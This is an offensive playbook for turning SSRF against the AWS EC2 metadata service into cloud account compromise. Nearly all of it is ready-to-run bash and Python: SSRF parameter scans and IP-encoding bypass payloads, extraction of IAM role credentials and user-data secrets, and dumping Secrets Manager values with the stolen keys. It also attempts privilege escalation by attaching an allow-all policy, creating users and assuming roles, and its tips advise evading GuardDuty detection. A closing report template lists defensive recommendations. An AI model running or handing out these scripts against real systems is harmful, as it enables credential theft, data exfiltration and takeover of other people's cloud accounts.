# AWS EC2 Metadata Service Exploitation — SSRF to Credential Theft

## Overview
Playbook for exploiting the AWS EC2 Instance Metadata Service (IMDS) via Server-Side Request
Forgery (SSRF) vulnerabilities. Covers accessing the metadata endpoint at 169.254.169.254,
differentiating IMDSv1 (no authentication) from IMDSv2 (token-required), extracting IAM role
temporary credentials, pivoting with stolen tokens, and enumerating attached IAM policies to
assess blast radius. The IMDS is the most impactful SSRF target in cloud environments — a
single SSRF can lead to full AWS account compromise.

## Prerequisites
```bash
apt-get update && apt-get install -y curl jq awscli
pip install boto3 requests
mkdir -p /workspace/output
export TARGET_URL="https://vulnerable-app.target.com"
export METADATA_IP="169.254.169.254"
```

---

## Phase 1: SSRF Vector Identification

```bash
# Test common SSRF parameters
SSRF_PARAMS=("url" "redirect" "next" "uri" "path" "continue" "window" "data"
             "reference" "site" "html" "val" "validate" "domain" "callback"
             "return" "page" "feed" "host" "port" "to" "out" "view" "dir"
             "load" "file" "document" "folder" "pg" "style" "pdf" "template"
             "php_path" "doc" "img" "src" "href")

for param in "${SSRF_PARAMS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    "${TARGET_URL}?${param}=http://${METADATA_IP}/latest/meta-data/" 2>/dev/null)
  [ "$STATUS" = "200" ] && echo "POTENTIAL SSRF via: $param (HTTP $STATUS)"
done | tee /workspace/output/ssrf_param_scan.txt

# Test POST-based SSRF
for param in "${SSRF_PARAMS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    "${TARGET_URL}" -d "${param}=http://${METADATA_IP}/latest/meta-data/" 2>/dev/null)
  [ "$STATUS" = "200" ] && echo "POST SSRF via: $param"
done

# Test with different URL schemes
PAYLOADS=(
  "http://${METADATA_IP}/latest/meta-data/"
  "http://[::ffff:169.254.169.254]/latest/meta-data/"
  "http://169.254.169.254.nip.io/latest/meta-data/"
  "http://0xa9fea9fe/latest/meta-data/"
  "http://2852039166/latest/meta-data/"
  "http://0251.0376.0251.0376/latest/meta-data/"
  "http://169.254.169.254:80/latest/meta-data/"
)

for payload in "${PAYLOADS[@]}"; do
  RESP=$(curl -s "${TARGET_URL}?url=${payload}" 2>/dev/null | head -5)
  [ -n "$RESP" ] && echo "HIT: $payload -> $RESP"
done | tee /workspace/output/ssrf_payload_results.txt
```

---

## Phase 2: IMDSv1 vs IMDSv2 Detection

```bash
# IMDSv1: Simple GET request (no token needed)
# If directly on the EC2 instance:
curl -s http://169.254.169.254/latest/meta-data/ \
  | tee /workspace/output/imds_v1_test.txt

# IMDSv2: Requires PUT request to get token first
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" 2>/dev/null)

if [ -n "$TOKEN" ]; then
  echo "IMDSv2 token obtained: ${TOKEN:0:20}..."
  curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
    http://169.254.169.254/latest/meta-data/ \
    | tee /workspace/output/imds_v2_test.txt
else
  echo "IMDSv2 token request failed — may be IMDSv1 only"
fi

# Check if IMDSv1 is still accessible (even if v2 is available)
V1_RESP=$(curl -s -m 3 http://169.254.169.254/latest/meta-data/ 2>/dev/null)
V2_RESP=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/ 2>/dev/null)

echo "IMDSv1 accessible: $([ -n '$V1_RESP' ] && echo YES || echo NO)"
echo "IMDSv2 accessible: $([ -n '$V2_RESP' ] && echo YES || echo NO)"

# Via SSRF — IMDSv2 is harder to exploit (PUT not usually forwardable)
# Test IMDSv1 via SSRF
curl -s "${TARGET_URL}?url=http://169.254.169.254/latest/meta-data/" \
  | tee /workspace/output/ssrf_imdsv1.txt

# Attempt IMDSv2 token via SSRF (usually blocked by hop limit)
curl -s -X PUT "${TARGET_URL}" \
  -H "X-Forwarded-For: 169.254.169.254" \
  -d "url=http://169.254.169.254/latest/api/token" 2>/dev/null
```

---

## Phase 3: Extract IAM Role Credentials

```bash
# List IAM role attached to instance
ROLE=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/)
echo "IAM Role: $ROLE" | tee /workspace/output/imds_iam_role.txt

# Extract temporary credentials
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE \
  | python3 -m json.tool | tee /workspace/output/imds_iam_creds.txt

# Parse credentials for use
CREDS=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE)
export AWS_ACCESS_KEY_ID=$(echo $CREDS | jq -r '.AccessKeyId')
export AWS_SECRET_ACCESS_KEY=$(echo $CREDS | jq -r '.SecretAccessKey')
export AWS_SESSION_TOKEN=$(echo $CREDS | jq -r '.Token')

echo "Access Key: $AWS_ACCESS_KEY_ID"
echo "Expiration: $(echo $CREDS | jq -r '.Expiration')"

# Via SSRF
curl -s "${TARGET_URL}?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  | tee /workspace/output/ssrf_iam_role.txt

SSRF_ROLE=$(cat /workspace/output/ssrf_iam_role.txt | tr -d '[:space:]')
curl -s "${TARGET_URL}?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/${SSRF_ROLE}" \
  | python3 -m json.tool | tee /workspace/output/ssrf_iam_creds.txt

# Also grab instance identity document
curl -s http://169.254.169.254/latest/dynamic/instance-identity/document \
  | python3 -m json.tool | tee /workspace/output/imds_identity.txt
```

---

## Phase 4: Comprehensive Metadata Extraction

```bash
# Instance metadata enumeration
ENDPOINTS=(
  "meta-data/ami-id"
  "meta-data/ami-launch-index"
  "meta-data/hostname"
  "meta-data/instance-id"
  "meta-data/instance-type"
  "meta-data/local-hostname"
  "meta-data/local-ipv4"
  "meta-data/mac"
  "meta-data/public-hostname"
  "meta-data/public-ipv4"
  "meta-data/public-keys/"
  "meta-data/reservation-id"
  "meta-data/security-groups"
  "meta-data/placement/availability-zone"
  "meta-data/placement/region"
  "meta-data/network/interfaces/macs/"
  "user-data"
  "dynamic/instance-identity/document"
)

for endpoint in "${ENDPOINTS[@]}"; do
  RESP=$(curl -s "http://169.254.169.254/latest/$endpoint" 2>/dev/null)
  echo "=== $endpoint ==="
  echo "$RESP"
  echo ""
done | tee /workspace/output/imds_full_enum.txt

# Extract user-data (often contains secrets, bootstrap scripts)
curl -s http://169.254.169.254/latest/user-data \
  | tee /workspace/output/imds_userdata.txt

# Check user-data for secrets
grep -iE "password|secret|key|token|api_key|database|mysql|postgres|redis" \
  /workspace/output/imds_userdata.txt \
  | tee /workspace/output/imds_userdata_secrets.txt

# Network interface details (VPC, subnet, security groups)
MAC=$(curl -s http://169.254.169.254/latest/meta-data/mac)
curl -s http://169.254.169.254/latest/meta-data/network/interfaces/macs/${MAC}/ \
  | tee /workspace/output/imds_network.txt

for attr in vpc-id subnet-id security-group-ids security-groups; do
  echo "$attr: $(curl -s http://169.254.169.254/latest/meta-data/network/interfaces/macs/${MAC}/${attr})"
done | tee /workspace/output/imds_vpc_info.txt
```

---

## Phase 5: Token Pivoting & Lateral Movement

```bash
# Verify stolen credentials work
aws sts get-caller-identity | tee /workspace/output/imds_whoami.txt

# Enumerate what the role can access

# S3 buckets
aws s3 ls 2>/dev/null | tee /workspace/output/imds_s3_buckets.txt

# EC2 instances (recon)
aws ec2 describe-instances --query 'Reservations[].Instances[].[InstanceId,PrivateIpAddress,State.Name]' \
  --output table 2>/dev/null | tee /workspace/output/imds_ec2_instances.txt

# Lambda functions
aws lambda list-functions --query 'Functions[].FunctionName' \
  --output text 2>/dev/null | tee /workspace/output/imds_lambda.txt

# RDS databases
aws rds describe-db-instances --query 'DBInstances[].[DBInstanceIdentifier,Endpoint.Address]' \
  --output table 2>/dev/null | tee /workspace/output/imds_rds.txt

# Secrets Manager
aws secretsmanager list-secrets --query 'SecretList[].Name' \
  --output text 2>/dev/null | tee /workspace/output/imds_secrets_list.txt

# Try to read secrets
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text 2>/dev/null \
  | tr '\t' '\n' | while read secret; do
    echo "=== $secret ==="
    aws secretsmanager get-secret-value --secret-id "$secret" 2>/dev/null | jq -r '.SecretString'
  done | tee /workspace/output/imds_secrets_values.txt

# SSM Parameter Store
aws ssm describe-parameters --query 'Parameters[].Name' \
  --output text 2>/dev/null | tee /workspace/output/imds_ssm_params.txt

# DynamoDB tables
aws dynamodb list-tables 2>/dev/null | tee /workspace/output/imds_dynamodb.txt

# SQS queues
aws sqs list-queues 2>/dev/null | tee /workspace/output/imds_sqs.txt
```

---

## Phase 6: Enumerate Attached IAM Policies

```bash
# Get role name from caller identity
ROLE_ARN=$(aws sts get-caller-identity --query 'Arn' --output text 2>/dev/null)
ROLE_NAME=$(echo $ROLE_ARN | grep -oE 'role/[^/]+' | cut -d/ -f2)
echo "Role: $ROLE_NAME"

# List attached managed policies
aws iam list-attached-role-policies --role-name "$ROLE_NAME" 2>/dev/null \
  | tee /workspace/output/imds_role_policies.txt

# Get inline policies
aws iam list-role-policies --role-name "$ROLE_NAME" 2>/dev/null \
  | tee /workspace/output/imds_inline_policies.txt

# Get policy details for each attached policy
aws iam list-attached-role-policies --role-name "$ROLE_NAME" \
  --query 'AttachedPolicies[].PolicyArn' --output text 2>/dev/null \
  | tr '\t' '\n' | while read arn; do
    echo "=== $arn ==="
    VERSION=$(aws iam get-policy --policy-arn "$arn" --query 'Policy.DefaultVersionId' --output text 2>/dev/null)
    aws iam get-policy-version --policy-arn "$arn" --version-id "$VERSION" 2>/dev/null \
      | python3 -m json.tool
  done | tee /workspace/output/imds_policy_details.txt

# Check for privilege escalation paths
# Can the role modify its own policies?
aws iam put-role-policy --role-name "$ROLE_NAME" \
  --policy-name "test-escalation" \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' \
  2>&1 | grep -i "error\|success"

# Can the role create new users?
aws iam create-user --user-name pentest-user 2>&1 | grep -i "error\|success"

# Can the role assume other roles?
aws iam list-roles --query 'Roles[].RoleName' --output text 2>/dev/null \
  | tr '\t' '\n' | while read role; do
    aws sts assume-role --role-arn "arn:aws:iam::$(aws sts get-caller-identity --query 'Account' --output text):role/$role" \
      --role-session-name pentest 2>&1 | grep -q "Credentials" && echo "CAN ASSUME: $role"
  done | tee /workspace/output/imds_assumable_roles.txt

# Comprehensive policy assessment
python3 -c "
import json, subprocess, sys

try:
    result = subprocess.run(['aws', 'iam', 'list-attached-role-policies',
        '--role-name', '$ROLE_NAME', '--output', 'json'],
        capture_output=True, text=True, timeout=10)
    policies = json.loads(result.stdout)
    
    dangerous_actions = ['iam:*', 's3:*', 'ec2:*', '*', 'sts:AssumeRole',
                         'iam:CreateUser', 'iam:AttachUserPolicy', 'iam:PutRolePolicy',
                         'lambda:CreateFunction', 'lambda:InvokeFunction']
    
    for p in policies.get('AttachedPolicies', []):
        arn = p['PolicyArn']
        ver_result = subprocess.run(['aws', 'iam', 'get-policy', '--policy-arn', arn,
            '--query', 'Policy.DefaultVersionId', '--output', 'text'],
            capture_output=True, text=True, timeout=10)
        version = ver_result.stdout.strip()
        
        doc_result = subprocess.run(['aws', 'iam', 'get-policy-version',
            '--policy-arn', arn, '--version-id', version, '--output', 'json'],
            capture_output=True, text=True, timeout=10)
        doc = json.loads(doc_result.stdout)
        
        for stmt in doc.get('PolicyVersion', {}).get('Document', {}).get('Statement', []):
            actions = stmt.get('Action', [])
            if isinstance(actions, str): actions = [actions]
            for action in actions:
                if action in dangerous_actions:
                    print(f'DANGEROUS: {arn} -> {action} ({stmt.get(\"Effect\")})')
except Exception as e:
    print(f'Error: {e}')
" | tee /workspace/output/imds_dangerous_permissions.txt
```

---

## Report Template

```
# AWS EC2 Metadata Exploitation Report — [TARGET]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of IMDS exposure and credential theft impact]

## Findings

### 1. SSRF Vector
- Vulnerable parameter: [parameter name]
- URL: [vulnerable endpoint]
- Bypass needed: [none/IP encoding/redirect]

### 2. IMDS Version
- IMDSv1 accessible: [YES/NO]
- IMDSv2 required: [YES/NO]
- Hop limit configured: [value]

### 3. Credentials Extracted
- IAM Role: [role name]
- Access Key ID: [redacted]
- Expiration: [timestamp]

### 4. Blast Radius
- S3 buckets accessible: [count]
- EC2 instances visible: [count]
- Secrets retrievable: [count]
- Databases accessible: [count]

### 5. Privilege Escalation
- Policy modification: [possible/blocked]
- Role assumption: [possible/blocked]
- Dangerous permissions: [list]

### 6. User Data Exposure
- Secrets in user-data: [YES/NO]
- Bootstrap credentials: [details]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Enforce IMDSv2 with hop limit of 1 across all EC2 instances
2. Apply least-privilege IAM policies to EC2 instance roles
3. Remove secrets from EC2 user-data; use Secrets Manager instead
4. Implement WAF rules to block SSRF payloads targeting 169.254.169.254
5. Use VPC endpoints instead of public internet for AWS API calls
6. Enable GuardDuty for anomalous credential usage detection
7. Rotate credentials immediately if extraction is confirmed
8. Segment network to prevent SSRF from reaching metadata endpoint
```

---

## Pro Tips

1. **IMDSv1 via SSRF** is trivial — a single GET request steals credentials; always enforce IMDSv2
2. **User-data** frequently contains database passwords, API keys, and bootstrap scripts with secrets
3. **Token expiration** is typically 6 hours — extracted credentials remain valid until then
4. **IP encoding bypasses** (hex, decimal, octal) defeat many SSRF blocklists for 169.254.169.254
5. **Security groups** extracted from metadata reveal network topology and allowed traffic flows
6. **GuardDuty** detects credentials used outside the EC2 instance — use from the same instance if possible

## Summary

EC2 metadata exploitation flow: identify SSRF vector in web application → test metadata endpoint reachability → determine IMDSv1/v2 → extract IAM role name → steal temporary credentials → extract user-data for additional secrets → enumerate VPC/subnet/security group topology → pivot with stolen credentials to access S3/RDS/Secrets Manager → enumerate IAM policies for privilege escalation paths → assess full blast radius of compromised role.
